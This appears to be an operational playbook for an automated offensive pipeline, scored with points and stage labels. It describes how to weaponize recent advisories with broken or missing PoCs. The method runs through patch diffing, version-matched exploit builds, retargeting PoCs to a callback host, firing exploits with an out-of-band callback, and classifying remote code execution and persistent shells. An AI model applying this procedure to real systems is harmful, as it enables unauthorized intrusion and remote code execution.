# Playbook: advisory → shell

The modal real-world access path is not a famous CVE. It is a recent advisory with a broken or
absent PoC, on a target that patched last quarter's news. This is the loop.

## 0. Candidate filter

Take only candidates that pass:

- exact version confirmed in the fingerprint (build number, not "8.x")
- advisory is public, PoC absent or version-locked
- the vulnerable component is reachable from our position
- exploitability class is believable for the time budget (auth bypass and RCE > self-XSS)

Unweaponized 1-day: **25 points**. Famous patched CVE: **5**. Rank accordingly.

## 1. Diff (novel-bug branch, S4B)

```
ghidriff <old-binary> <new-binary> --output art/$HOST/diff.md
```

Advisory names the fixed function. The change is the bug. Read the diff for: added bounds checks,
new sanitisation, changed trust decision, new auth branch. A check that appeared is a bypass that
exists on the old build.

Source available → semgrep with a rule shaped on the patch, or CodeQL if the codebase is indexed.
Fuzzing only for parsers and network state machines (`boofuzz`), never for auth logic.

## 2. Build (matched, not latest)

```
exploits/<name>/Dockerfile        FROM <target-distro>:<target-release>
                                  # exact runtime version from the fingerprint
```

Never `pip install` unpinned inside it. Windows: `x86_64-w64-mingw32-gcc`, `cargo build
--target x86_64-pc-windows-gnu`, `GOOS=windows GOARCH=amd64`. Ship the container definition with
the exploit; an exploit nobody can rebuild is a note.

## 3. Retarget

Fixed offsets from the offset listed in the PoC's version. Hardcoded `127.0.0.1` → callback host.
Interactive prompt → flag. Threads fixed. Payload sized to the real buffer. Timeout wrapper.

## 4. Fire

```
scripts/h.sh $HOST exploit -- ./exploits/<name>/run.sh --target $HOST --port <p> --callback $(cat art/$HOST/oob.domain)
python3 scripts/oob.py poll $HOST
```

No OOB hit within the timeout → one retry with a different encoding, then record why and hand back.
20 minutes per version, hard.

## 5. Classify honestly

| Observed | Class | Satisfies |
|---|---|---|
| 500 / stack trace | nothing | — |
| crash, service restarts | `verified_trigger` at best | not RCE |
| controlled crash (offset in EIP, marker in memory) | `verified_trigger` | S4 |
| arbitrary command output | `verified_rce` | S5 |
| command output that survives a reconnect | `shell_survives` | S6 |

Two different commands, not one command twice. `uid=33` alone is execution but version-locked
execution is worthless if the shell dies on the next request.

## 6. Hand back

`exploits/<name>/README.md`: target version, container, invocation, output hash, and what breaks
it. Then the verifier. Then `state.py advance`.

## Anti-patterns

- Assuming a PoC repo is correct because it has stars.
- Running a lab-shaped PoC at the target by editing three lines.
- Reporting a Metasploit `Check` result as execution.
- Grinding past 20 minutes on one version — that is the signal the fingerprint is wrong.
